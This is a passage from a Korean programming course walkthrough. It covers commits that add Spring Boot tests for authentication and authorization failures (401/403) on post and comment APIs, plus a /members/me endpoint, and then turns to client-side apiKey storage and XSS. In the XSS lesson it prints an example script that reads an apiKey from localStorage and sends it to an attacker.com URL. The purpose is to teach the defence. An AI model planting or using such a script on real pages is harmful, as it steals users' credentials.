이번 강은 그 첫 번째로, `Authorization` 헤더 없이 글을 쓰면 `401-1 로그인 후 이용해주세요.`가 나오는지 확인합니다. 메시지도 사용자에게 보여 주기 좋은 문장으로 바꿉니다. 커밋은 032 하나입니다.

### 커밋 032: 인증 헤더 없이 글 쓰기 → `401-1 로그인 후 이용해주세요.` 테스트 추가 (37강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/rq/Rq.java` | `Authorization` 헤더가 없을 때의 메시지를 `로그인 후 이용해주세요.`로 변경 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | `t10` "글 쓰기, without authorization header" 추가 |

로그인하지 않은 사용자가 글 쓰기를 요청하면 401로 막히는지를 테스트로 고정합니다. 이전 메시지 `Authorization 헤더가 존재하지 않습니다.`는 개발자 관점의 설명이라, 사용자가 무엇을 해야 하는지 알 수 있는 문장으로 바꿨습니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 인증 정보 없음 | `POST /api/v1/posts`, `Authorization` 헤더 없음 | 401, `{"resultCode":"401-1","msg":"로그인 후 이용해주세요."}` |

#### 코드 상세 설명

> 줄 번호는 032 커밋(원본 태그 037) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Rq.java`**

```java
16      public Member getActor() {
17          String headerAuthorization = req.getHeader("Authorization");
18
19          if (headerAuthorization == null || headerAuthorization.isBlank())
20              throw new ServiceException("401-1", "로그인 후 이용해주세요.");
21
22          if (!headerAuthorization.startsWith("Bearer "))
23              throw new ServiceException("401-2", "Authorization 헤더가 Bearer 형식이 아닙니다.");
...
27          Member member = memberService
28                  .findByApiKey(apiKey)
29                  .orElseThrow(() -> new ServiceException("401-3", "API 키가 유효하지 않습니다."));
```

- **[19~20]** 헤더가 아예 없거나 빈 문자열이면 "로그인하지 않은 사용자"로 봅니다. 결과 코드는 그대로 `401-1`이고 메시지만 바뀌었습니다.
- **[22~29]** 나머지 두 실패(`401-2` 형식 오류, `401-3` 잘못된 키)는 그대로입니다. 인증 실패는 이렇게 세 갈래이고, 38강에서 `401-3`도 테스트합니다.

**② `ApiV1PostControllerTest.java`**

```java
166     @Test
167     @DisplayName("글 쓰기, without authorization header")
168     void t10() throws Exception {
169         ResultActions resultActions = mvc
170                 .perform(
171                         post("/api/v1/posts")
172                                 .contentType(MediaType.APPLICATION_JSON)
173                                 .content("""
174                                         {
175                                             "title": "제목",
176                                             "content": "내용"
177                                         }
178                                         """)
179                 )
180                 .andDo(print());
181
182         resultActions
183                 .andExpect(handler().handlerType(ApiV1PostController.class))
184                 .andExpect(handler().methodName("write"))
185                 .andExpect(status().isUnauthorized())
186                 .andExpect(jsonPath("$.resultCode").value("401-1"))
187                 .andExpect(jsonPath("$.msg").value("로그인 후 이용해주세요."));
188     }
```

- **[171~178]** 정상 글 쓰기 테스트와 같은 본문을 보내되, `.header("Authorization", ...)` 줄만 뺐습니다. 본문은 유효하므로, 실패한다면 원인은 인증뿐입니다.
- **[183~184]** 요청이 `ApiV1PostController.write`까지 도달했는지 확인합니다. 아직 스프링 시큐리티 같은 필터가 없으므로, 인증 확인은 컨트롤러 안의 `rq.getActor()`에서 일어납니다.
- **[185]** `isUnauthorized()`는 HTTP 401입니다. `RsData`가 결과 코드 `401-1`의 앞부분으로 상태 코드를 정하기 때문입니다.
- **[186~187]** 응답 본문의 결과 코드와 바뀐 메시지를 확인합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (17개)

## 38강: 잘못된 API 키, 남의 글 수정/삭제 테스트

37강에 이어 인증·인가 실패 테스트를 늘립니다. 이번 강에서는 글 API에 세 가지 실패 상황을 추가합니다.

| 커밋 | 테스트 | 상황 | 기대 응답 |
|---|---|---|---|
| 033 | `t11` 글 쓰기, with wrong authorization header | 존재하지 않는 `apiKey`로 글 쓰기 (인증 실패) | 401, `401-3` `API 키가 유효하지 않습니다.` |
| 034 | `t12` 글 수정, without permission | `user3`이 `user1`의 1번 글 수정 (인가 실패) | 403, `403-1` `1번 글 수정 권한이 없습니다.` |
| 035 | `t13` 글 삭제, without permission | `user3`이 `user1`의 1번 글 삭제 (인가 실패) | 403, `403-2` `1번 글 삭제 권한이 없습니다.` |

401은 "누군지 모르겠다(인증 실패)", 403은 "누군지는 알지만 권한이 없다(인가 실패)"입니다. 034에서는 권한 없음 메시지에 글·댓글 번호를 넣도록 엔티티 코드도 함께 고칩니다.

### 커밋 033: 잘못된 API 키로 글 쓰기 → `401-3` 테스트 추가 (38강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | `t11` "글 쓰기, with wrong authorization header" 추가 |

테스트만 추가하는 커밋입니다. `Authorization` 헤더는 `Bearer` 형식으로 제대로 보냈지만 그 안의 API 키가 DB에 없는 값이면, `Rq.getActor()`의 세 번째 검사(커밋 032에서 본 `Rq.java`의 [27~29]줄)에 걸려 401이 나오는지 확인합니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 잘못된 apiKey | `POST /api/v1/posts`, `Authorization: Bearer wrong-api-key` | 401, `{"resultCode":"401-3","msg":"API 키가 유효하지 않습니다."}` |

#### 코드 상세 설명

> 줄 번호는 033 커밋(원본 태그 038) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostControllerTest.java`**

```java
190     @Test
191     @DisplayName("글 쓰기, with wrong authorization header")
192     void t11() throws Exception {
193         ResultActions resultActions = mvc
194                 .perform(
195                         post("/api/v1/posts")
196                                 .header("Authorization", "Bearer wrong-api-key")
197                                 .contentType(MediaType.APPLICATION_JSON)
...
205                 .andDo(print());
206
207         resultActions
208                 .andExpect(handler().handlerType(ApiV1PostController.class))
209                 .andExpect(handler().methodName("write"))
210                 .andExpect(status().isUnauthorized())
211                 .andExpect(jsonPath("$.resultCode").value("401-3"))
212                 .andExpect(jsonPath("$.msg").value("API 키가 유효하지 않습니다."));
213     }
```

- **[196]** 37강의 `t10`과 다른 점은 이 한 줄입니다. 헤더는 있고 `Bearer ` 접두사도 맞으므로 `401-1`, `401-2` 검사는 통과합니다. 하지만 `wrong-api-key`를 가진 회원은 없으므로 `memberService.findByApiKey`가 빈 `Optional`을 돌려주고, `orElseThrow`가 `401-3` 예외를 던집니다.
- **[210~212]** 상태 401과 결과 코드 `401-3`, 메시지를 확인합니다. 같은 401이라도 결과 코드 뒷자리로 "헤더 없음(1)"과 "키가 틀림(3)"을 구분할 수 있습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (18개)

### 커밋 034: 남의 글 수정 → `403-1` 테스트 추가, 권한 메시지에 번호 포함 (38강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/entity/Post.java` | 권한 없음 메시지를 `%d번 글 수정/삭제 권한이 없습니다.`로 변경 |
| `src/main/java/com/back/domain/post/postComment/entity/PostComment.java` | 권한 없음 메시지를 `%d번 댓글 수정/삭제 권한이 없습니다.`로 변경 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | `t12` "글 수정, without permission" 추가 |

로그인은 했지만 **다른 사람의 글**을 수정하려 하면 403으로 막히는지 확인합니다. 테스트 데이터(`BaseInitData`)에서 1번 글은 `user1`이 썼으므로, `user3`의 API 키로 요청하면 인증은 통과하고 인가에서 걸립니다. 메시지에 몇 번 글인지 들어가도록 엔티티의 네 메시지(글 수정/삭제, 댓글 수정/삭제)를 한꺼번에 바꿨습니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 다른 사람 글 수정 | `PUT /api/v1/posts/1`, `user3`의 apiKey, 본문 `{"title":"제목 new","content":"내용 new"}` | 403, `{"resultCode":"403-1","msg":"1번 글 수정 권한이 없습니다."}` |

#### 코드 상세 설명

> 줄 번호는 034 커밋(원본 태그 038-2) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Post.java`**

```java
63      public void checkActorCanModify(Member actor) {
64          if (!author.equals(actor))
65              throw new ServiceException("403-1", "%d번 글 수정 권한이 없습니다.".formatted(getId()));
66      }
67
68      public void checkActorCanDelete(Member actor) {
69          if (!author.equals(actor))
70              throw new ServiceException("403-2", "%d번 글 삭제 권한이 없습니다.".formatted(getId()));
71      }
```

- **[65], [70]** `"...".formatted(값)`은 `String.format`과 같아서 `%d` 자리에 정수가 들어갑니다. `getId()`는 `BaseEntity`의 `@Getter`로 만들어진 id 조회 메서드입니다. 엔티티 안에서 자기 id를 쓰므로 컨트롤러에서 번호를 따로 넘길 필요가 없습니다.

**② `PostComment.java`**

```java
34      public void checkActorCanModify(Member actor) {
35          if (!author.equals(actor))
36              throw new ServiceException("403-1", "%d번 댓글 수정 권한이 없습니다.".formatted(getId()));
37      }
38
39      public void checkActorCanDelete(Member actor) {
40          if (!author.equals(actor))
41              throw new ServiceException("403-2", "%d번 댓글 삭제 권한이 없습니다.".formatted(getId()));
42      }
```

- **[36], [41]** 댓글도 같은 방식입니다. 댓글 쪽 테스트는 39강에서 추가합니다.

**③ `ApiV1PostControllerTest.java`**

```java
246     @Test
247     @DisplayName("글 수정, without permission")
248     void t12() throws Exception {
249         int id = 1;
250
251         Member actor = memberService.findByUsername("user3").get();
252         String actorApiKey = actor.getApiKey();
253
254         ResultActions resultActions = mvc
255                 .perform(
256                         put("/api/v1/posts/" + id)
257                                 .header("Authorization", "Bearer " + actorApiKey)
...
266                 .andDo(print());
267
268         resultActions
269                 .andExpect(handler().handlerType(ApiV1PostController.class))
270                 .andExpect(handler().methodName("modify"))
271                 .andExpect(status().isForbidden())
272                 .andExpect(jsonPath("$.resultCode").value("403-1"))
273                 .andExpect(jsonPath("$.msg").value("%d번 글 수정 권한이 없습니다.".formatted(id)));
274     }
```

- **[249]** 1번 글은 `user1`의 글입니다.
- **[251~252]** 작성자가 아닌 `user3`을 DB에서 꺼내 그 사람의 실제 API 키를 씁니다. 키가 진짜이므로 `Rq.getActor()`는 `user3`을 돌려줍니다(인증 성공).
- **[256~257]** `user3`으로 1번 글 수정을 요청합니다. 본문은 유효하게 보내서 400이 아니라 권한 문제만 남게 했습니다.
- **[271]** `isForbidden()`은 HTTP 403입니다. 컨트롤러의 `post.checkActorCanModify(actor)`에서 `user1 ≠ user3`이라 예외가 납니다.
- **[273]** 테스트에서도 같은 `formatted(id)`로 기대 메시지 `1번 글 수정 권한이 없습니다.`를 만듭니다.

**테스트 결과**: `./gradlew test` 전체 통과 (19개)

### 커밋 035: 남의 글 삭제 → `403-2` 테스트 추가 (38강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | `t13` "글 삭제, without permission" 추가 |

테스트만 추가하는 커밋입니다. 034의 수정 테스트와 같은 상황을 삭제에 적용합니다. 커밋 031(36강) 전에는 글 삭제 권한 오류가 `403-1 글 수정 권한이 없습니다.`로 나갔는데, 이 테스트가 이제 `403-2`와 삭제 메시지를 확인하므로 같은 실수가 다시 생기면 바로 드러납니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 다른 사람 글 삭제 | `DELETE /api/v1/posts/1`, `user3`의 apiKey | 403, `{"resultCode":"403-2","msg":"1번 글 삭제 권한이 없습니다."}` |

#### 코드 상세 설명

> 줄 번호는 035 커밋(원본 태그 038-3) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostControllerTest.java`**

```java
300     @Test
301     @DisplayName("글 삭제, without permission")
302     void t13() throws Exception {
303         int id = 1;
304
305         Member actor = memberService.findByUsername("user3").get();
306         String actorApiKey = actor.getApiKey();
307
308         ResultActions resultActions = mvc
309                 .perform(
310                         delete("/api/v1/posts/" + id)
311                                 .header("Authorization", "Bearer " + actorApiKey)
312                 )
313                 .andDo(print());
314
315         resultActions
316                 .andExpect(handler().handlerType(ApiV1PostController.class))
317                 .andExpect(handler().methodName("delete"))
318                 .andExpect(status().isForbidden())
319                 .andExpect(jsonPath("$.resultCode").value("403-2"))
320                 .andExpect(jsonPath("$.msg").value("%d번 글 삭제 권한이 없습니다.".formatted(id)));
321     }
```

- **[303~306]** `t12`와 같이 `user1`의 1번 글에 `user3`의 API 키로 요청합니다.
- **[310~311]** `DELETE`는 본문이 없으므로 헤더만 붙입니다.
- **[317]** 컨트롤러의 `delete` 메서드가 처리했는지 확인합니다. 여기서 `post.checkActorCanDelete(actor)`가 예외를 던집니다.
- **[318~320]** 403, `403-2`, `1번 글 삭제 권한이 없습니다.`를 확인합니다. 수정(`403-1`)과 결과 코드가 다른지까지 검사하는 셈입니다.

**테스트 결과**: `./gradlew test` 전체 통과 (20개)

## 39강: 남의 댓글 수정/삭제 테스트

38강에서 글에 대해 만든 "권한 없음" 테스트를 댓글에도 똑같이 만듭니다. 댓글 엔티티의 권한 메시지는 이미 38강(커밋 034)에서 `%d번 댓글 ... 권한이 없습니다.`로 바꿔 두었으므로, 이번 강은 테스트만 추가합니다. 테스트 데이터에서 1번 글의 1번 댓글(`댓글 1-1`)은 `user1`이 썼으므로, 여기에 `user3`으로 요청합니다.

| 커밋 | 테스트 | 상황 | 기대 응답 |
|---|---|---|---|
| 036 | `t6` 댓글 수정, without permission | `user3`이 `user1`의 1번 댓글 수정 | 403, `403-1` `1번 댓글 수정 권한이 없습니다.` |
| 037 | `t7` 댓글 삭제, without permission | `user3`이 `user1`의 1번 댓글 삭제 | 403, `403-2` `1번 댓글 삭제 권한이 없습니다.` |

37~39강을 거치며 추가된 인증·인가 실패 테스트를 모으면 다음과 같습니다.

| 강 | 대상 | 상황 | 응답 |
|---|---|---|---|
| 37 | 글 쓰기 | 인증 정보(헤더) 없음 | 401 `401-1` |
| 38 | 글 쓰기 | 잘못된 apiKey | 401 `401-3` |
| 38 | 글 수정 | 다른 사람 글 | 403 `403-1` |
| 38 | 글 삭제 | 다른 사람 글 | 403 `403-2` |
| 39 | 댓글 수정 | 다른 사람 댓글 | 403 `403-1` |
| 39 | 댓글 삭제 | 다른 사람 댓글 | 403 `403-2` |

### 커밋 036: 남의 댓글 수정 → `403-1` 테스트 추가 (39강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java` | `t6` "댓글 수정, without permission" 추가 |

테스트만 추가하는 커밋입니다. 38강의 글 수정 테스트(`t12`)와 같은 구조로, 작성자가 아닌 사람이 댓글을 수정하면 403이 나오는지 확인합니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 다른 사람 댓글 수정 | `PUT /api/v1/posts/1/comments/1`, `user3`의 apiKey, 본문 `{"content":"내용 new"}` | 403, `{"resultCode":"403-1","msg":"1번 댓글 수정 권한이 없습니다."}` |

#### 코드 상세 설명

> 줄 번호는 036 커밋(원본 태그 039) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostCommentControllerTest.java`**

```java
158     @Test
159     @DisplayName("댓글 수정, without permission")
160     void t6() throws Exception {
161         int postId = 1;
162         int id = 1;
163
164         Member actor = memberService.findByUsername("user3").get();
165         String actorApiKey = actor.getApiKey();
166
167         ResultActions resultActions = mvc
168                 .perform(
169                         put("/api/v1/posts/%d/comments/%d".formatted(postId, id))
170                                 .header("Authorization", "Bearer " + actorApiKey)
171                                 .contentType(MediaType.APPLICATION_JSON)
172                                 .content("""
173                                         {
174                                             "content": "내용 new"
175                                         }
176                                         """)
177                 )
178                 .andDo(print());
179
180         resultActions
181                 .andExpect(handler().handlerType(ApiV1PostCommentController.class))
182                 .andExpect(handler().methodName("modify"))
183                 .andExpect(status().isForbidden())
184                 .andExpect(jsonPath("$.resultCode").value("403-1"))
185                 .andExpect(jsonPath("$.msg").value("%d번 댓글 수정 권한이 없습니다.".formatted(id)));
186     }
```

- **[161~162]** 댓글 URL에는 글 번호와 댓글 번호가 둘 다 필요합니다. 1번 글의 1번 댓글은 `user1`이 썼습니다.
- **[164~165]** 작성자가 아닌 `user3`의 실제 API 키를 씁니다. 인증은 통과합니다.
- **[169]** `"/api/v1/posts/%d/comments/%d".formatted(postId, id)`로 `/api/v1/posts/1/comments/1`을 만듭니다.
- **[172~176]** 댓글 수정 본문은 `content` 하나이고, 2자 이상이라 유효성 검사는 통과합니다.
- **[182~185]** `ApiV1PostCommentController.modify`에서 `postComment.checkActorCanModify(actor)`가 던진 `403-1`과 번호가 들어간 메시지를 확인합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (21개)

### 커밋 037: 남의 댓글 삭제 → `403-2` 테스트 추가 (39강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java` | `t7` "댓글 삭제, without permission" 추가 (기존 `t3` 앞에 빈 줄 하나도 추가) |

테스트만 추가하는 커밋입니다. 036의 수정 테스트를 삭제에 적용합니다. 댓글 삭제도 36강 전에는 `403-1`을 썼는데, 이제 `403-2`를 확인합니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 다른 사람 댓글 삭제 | `DELETE /api/v1/posts/1/comments/1`, `user3`의 apiKey | 403, `{"resultCode":"403-2","msg":"1번 댓글 삭제 권한이 없습니다."}` |

#### 코드 상세 설명

> 줄 번호는 037 커밋(원본 태그 039-2) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostCommentControllerTest.java`**

```java
127     @Test
128     @DisplayName("댓글 삭제, without permission")
129     void t7() throws Exception {
130         int postId = 1;
131         int id = 1;
132
133         Member actor = memberService.findByUsername("user3").get();
134         String actorApiKey = actor.getApiKey();
135
136         ResultActions resultActions = mvc
137                 .perform(
138                         delete("/api/v1/posts/%d/comments/%d".formatted(postId, id))
139                                 .header("Authorization", "Bearer " + actorApiKey)
140                 )
141                 .andDo(print());
142
143         resultActions
144                 .andExpect(handler().handlerType(ApiV1PostCommentController.class))
145                 .andExpect(handler().methodName("delete"))
146                 .andExpect(status().isForbidden())
147                 .andExpect(jsonPath("$.resultCode").value("403-2"))
148                 .andExpect(jsonPath("$.msg").value("%d번 댓글 삭제 권한이 없습니다.".formatted(id)));
149     }
```

- **[130~134]** `t6`과 같이 `user1`의 1번 댓글에 `user3`으로 요청합니다.
- **[138~139]** 삭제는 본문 없이 헤더만 보냅니다.
- **[145~148]** `ApiV1PostCommentController.delete`의 `postComment.checkActorCanDelete(actor)`가 던진 403, `403-2`, `1번 댓글 삭제 권한이 없습니다.`를 확인합니다.
- 테스트 메서드 이름 `t7`은 추가된 순서대로 붙인 번호라, 파일 안의 위치(삭제 테스트 `t3` 바로 뒤)와는 순서가 다릅니다.

**테스트 결과**: `./gradlew test` 전체 통과 (22개)

## 40강: 내 정보 API

로그인한 사용자가 자기 정보를 받아 오는 `GET /api/v1/members/me`를 만듭니다. 프론트엔드에서 "지금 로그인한 사람이 누구인지" 화면에 보여 줄 때 쓰는 API입니다. 지금까지 만든 `Rq.getActor()`가 요청 헤더의 API 키로 회원을 찾아 주므로, 컨트롤러는 그 회원을 `MemberDto`로 감싸 돌려주기만 하면 됩니다.

18강부터 해 온 것처럼 테스트를 먼저 쓰고(038) 구현합니다(039). 로그인하지 않고 호출하면 `Rq.getActor()`가 `401-1 로그인 후 이용해주세요.`를 내고, 로그인한 상태면 회원 정보가 나옵니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 로그인 안 함 | `GET /api/v1/members/me`, 헤더 없음 | 401, `{"resultCode":"401-1","msg":"로그인 후 이용해주세요."}` |
| 로그인 함 | `GET /api/v1/members/me`, `Authorization: Bearer <user1의 apiKey>` | 200, `{"resultCode":"200-1","msg":"유저1님의 정보입니다.","data":{"id":3,"createDate":"...","modifyDate":"...","name":"유저1"}}` |

### 커밋 038: 내 정보 API 테스트 추가 (40강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | `t3` "내 정보" 추가, `get` 정적 import 추가 |

구현 전에 테스트를 먼저 씁니다. 아직 `ApiV1MemberController`에 `me` 메서드와 `/me` 매핑이 없으므로, 이 커밋에서는 이 테스트가 실패합니다. 다음 커밋(039)에서 구현합니다.

#### 코드 상세 설명

> 줄 번호는 038 커밋(원본 태그 040) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberControllerTest.java`**

```java
17  import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
...
97      @Test
98      @DisplayName("내 정보")
99      void t3() throws Exception {
100         Member actor = memberService.findByUsername("user1").get();
101         String actorApiKey = actor.getApiKey();
102
103         ResultActions resultActions = mvc
104                 .perform(
105                         get("/api/v1/members/me")
106                                 .header("Authorization", "Bearer " + actorApiKey)
107                 )
108                 .andDo(print());
109
110         Member member = memberService.findByUsername("user1").get();
111
112         resultActions
113                 .andExpect(handler().handlerType(ApiV1MemberController.class))
114                 .andExpect(handler().methodName("me"))
115                 .andExpect(status().isOk())
116                 .andExpect(jsonPath("$.resultCode").value("200-1"))
117                 .andExpect(jsonPath("$.msg").value("%s님의 정보입니다.".formatted(member.getName())))
118                 .andExpect(jsonPath("$.data").exists())
119                 .andExpect(jsonPath("$.data.id").value(member.getId()))
120                 .andExpect(jsonPath("$.data.createDate").value(Matchers.startsWith(member.getCreateDate().toString().substring(0, 20))))
121                 .andExpect(jsonPath("$.data.modifyDate").value(Matchers.startsWith(member.getModifyDate().toString().substring(0, 20))))
122                 .andExpect(jsonPath("$.data.name").value(member.getName()));
123     }
```

- **[17]** 이 테스트 클래스는 지금까지 `post` 요청만 했으므로, GET 요청을 만드는 `MockMvcRequestBuilders.get`을 새로 import합니다.
- **[100~101, 106]** `user1`의 API 키로 로그인한 상태를 흉내 냅니다.
- **[105]** 요청에 회원 id가 없습니다. "나"가 누구인지는 URL이 아니라 `Authorization` 헤더로 서버가 알아냅니다.
- **[110]** 기대값을 만들기 위해 `user1`을 다시 조회합니다.
- **[113~114]** `ApiV1MemberController.me`가 처리해야 합니다.
- **[116~117]** 결과 코드 `200-1`, 메시지 `유저1님의 정보입니다.`(`getName()`은 닉네임을 돌려줍니다).
- **[118~122]** `data`가 `MemberDto` 모양(`id`, `createDate`, `modifyDate`, `name`)인지 확인합니다. 날짜는 앞 20글자만 비교하는데, 18강 회원가입 테스트와 같은 이유로 JSON으로 바뀌면서 소수점 아래 자릿수가 달라질 수 있기 때문입니다. `apiKey`는 확인하지 않습니다. `MemberDto`에는 `apiKey`가 없습니다.

**테스트 결과**: `./gradlew test` 23개 중 1개 실패

- 실패: `ApiV1MemberControllerTest > 내 정보`

### 커밋 039: 내 정보 API `GET /api/v1/members/me` 구현 (40강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | `Rq` 주입, `me` 메서드 추가, `web.bind.annotation` import를 `*`로 합침 |

038에서 쓴 테스트를 통과시키는 구현입니다. 로그인한 사람(`actor`)을 `Rq`로 알아내 그대로 `MemberDto`로 돌려줍니다.

#### 코드 상세 설명

> 줄 번호는 039 커밋(원본 태그 040-2) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberController.java`**

```java
16  import org.springframework.web.bind.annotation.*;
...
18  @RestController
19  @RequestMapping("/api/v1/members")
20  @RequiredArgsConstructor
21  @Tag(name = "ApiV1MemberController", description = "API 회원 컨트롤러")
22  public class ApiV1MemberController {
23      private final MemberService memberService;
24      private final Rq rq;
...
97      @GetMapping("/me")
98      @Transactional(readOnly = true)
99      public RsData<MemberDto> me() {
100         Member actor = rq.getActor();
101
102         return new RsData<>(
103                 "200-1",
104                 "%s님의 정보입니다.".formatted(actor.getName()),
105                 new MemberDto(actor)
106         );
107     }
```

- **[16]** `GetMapping`이 새로 필요해서, 하나씩 쓰던 `PostMapping`, `RequestBody`, `RequestMapping`, `RestController` import를 `*` 하나로 합쳤습니다.
- **[24]** 글 컨트롤러에서 쓰던 `Rq`를 회원 컨트롤러에도 주입합니다. `final` 필드라 `@RequiredArgsConstructor`가 만든 생성자로 들어옵니다.
- **[97]** 클래스의 `/api/v1/members`와 합쳐 `GET /api/v1/members/me`가 됩니다.
- **[98]** 조회만 하므로 `readOnly = true` 트랜잭션입니다.
- **[100]** 이 한 줄에 인증이 모두 들어 있습니다. 헤더가 없으면 `401-1`, 형식이 틀리면 `401-2`, 키가 틀리면 `401-3` 예외가 나고, 통과하면 로그인한 회원이 돌아옵니다. 그래서 "로그인 안 했을 때 401"을 위해 따로 코드를 쓸 필요가 없습니다.
- **[105]** `MemberDto`에는 `id`, `createDate`, `modifyDate`, `name`만 있습니다. 비밀번호나 `apiKey`는 응답에 나가지 않습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (23개)

# 2부: HTTP ONLY 쿠키 (41강~59강)

## 41강: apiKey를 어디에 저장할까, 일반 변수 vs 로컬 스토리지 (커밋 없음)

40강까지 서버는 `Authorization: Bearer {apiKey}` 헤더로 "누가 요청했는지"를 알아냈습니다. 그런데 브라우저 쪽에서 보면 문제가 하나 남습니다. **인증정보는 요청할 때마다 매번 붙여야 하므로**, 로그인 응답으로 받은 `apiKey`를 어딘가에 계속 보관해 둬야 합니다.

```js
// 인증정보 없음: 1번 글이 비밀글이라면 조회 실패
const response = await fetch("http://localhost:8080/api/v1/posts/1");

// 인증정보 있음: 로컬 스토리지에서 꺼내 헤더에 붙임
const apiKey = localStorage.getItem("apiKey");
const response = await fetch("http://localhost:8080/api/v1/posts/1", {
    headers: {
        Authorization: `Bearer ${apiKey}`
    }
});
```

- **일반 변수**(JS 변수)에 저장하면 페이지를 새로고침하거나 다른 페이지로 이동하는 순간 값이 사라집니다. 강의의 CodePen 예제에서도 새로고침하면 카운트가 다시 0부터 시작합니다. 로그인도 매번 다시 해야 합니다.
- **로컬 스토리지**(`localStorage`)에 저장하면 브라우저를 껐다 켜거나 페이지를 이동해도 값이 남습니다. 크롬 개발자 도구 Application 탭 → Local Storage에서 저장된 값을 볼 수 있고, 새로고침해도 이전 값(예제에서는 37)부터 이어집니다.
- 그래서 지금까지의 방식이라면 "apiKey는 로컬 스토리지에 저장하고, 요청마다 꺼내서 `Authorization` 헤더에 넣는다"가 자연스러운 선택입니다.

브라우저는 apiKey를 **쿠키**에 저장할 수도 있습니다. 2부(41강~)에서는 로컬 스토리지 방식의 약점(42~43강, XSS)을 짚고, 그 대안으로 **HttpOnly 쿠키**에 apiKey를 담는 방식(44~52강)으로 옮겨 갑니다.

## 42강: XSS 공격 (커밋 없음)

**XSS**(Cross Site Scripting)는 웹 애플리케이션의 취약점으로, 권한이 없는 사용자가 웹 페이지에 **스크립트를 삽입**하는 공격입니다. 삽입된 악성 스크립트는 그 페이지를 보는 **다른 사용자의 브라우저에서 실행**되어 정보를 빼가거나 비정상적인 동작을 합니다.

대표적인 예는 게시글 본문에 `<script>`를 넣는 것입니다. XSS 대비가 안 된 페이지에서 아래 글을 쓰면, 이 글을 보는 모든 사람의 브라우저에서 스크립트가 실행됩니다.

```html
안녕하세요.

이번 겨울 너무 좋네요!! ^ ^

<script>
  // 해커 서버로 apiKey를 전송
  const apiKey = localStorage.getItem('apiKey');
  if (apiKey) {
    new Image().src = `https://attacker.com/steal?apiKey=${apiKey}`;
  }
</script>
```

41강에서 apiKey를 로컬 스토리지에 두었는데, 로컬 스토리지는 **같은 페이지의 자바스크립트라면 누구나 읽을 수 있습니다.** 그래서 이런 스크립트 한 줄로 apiKey가 해커 서버로 넘어갑니다(`new Image().src`에 주소를 넣기만 해도 브라우저가 그 주소로 요청을 보냅니다).

**방어는 기본으로 되어 있습니다.** 타임리프와 리액트는 값을 출력할 때 HTML을 이스케이프(`<`를 `&lt;`처럼 글자로 바꿈)해서 태그가 실행되지 않게 합니다.

| | 방어함 (HTML 이스케이프) | 방어 안 함 (HTML 그대로 출력) |
|---|---|---|
| 타임리프 | `<p th:text="${content}"></p>`, `[[${content}]]` | `<p th:utext="${content}"></p>`, `[(${content})]` |
| 리액트 | `<p>{content}</p>` | `<p dangerouslySetInnerHTML={{ __html: content }}></p>` |

**그런데 일부러 방어를 꺼야 하는 곳이 있습니다.** 게시글 본문처럼 사용자가 굵은 글씨, 기울임, 색상 같은 HTML 꾸밈을 쓰게 하려면 이스케이프를 끄고 태그가 실행되게 해야 합니다. 자유도는 높아지지만 위험도 함께 커집니다. 이때는 입력값 검증·필터링, HTML 인코딩, CSP(Content Security Policy) 같은 방법으로 막아야 하지만, **필터링 로직에 허점이 있으면 결국 XSS가 뚫릴 수 있습니다.**

## 43강: XSS로 apiKey를 탈취당하는 시나리오 (커밋 없음)

42강의 내용을 하나의 이야기로 엮으면, "apiKey를 로컬 스토리지에 저장하는 방식"이 왜 위험한지 드러납니다.

1. 현재 apiKey를 **로컬 스토리지**에 저장하고 있습니다.
2. "게시글 본문에 이미지와 style을 허용해 달라"는 요구사항이 생깁니다.
3. 본문 입력·출력 시 필터링 로직을 넣고, 본문 출력의 HTML 이스케이프를 끕니다. 이제 본문에 이미지, style 태그 등을 쓸 수 있습니다.
4. 해커가 필터링 로직의 허점을 이용해 **악성 자바스크립트가 들어 있는 글(5번 글)** 을 씁니다.
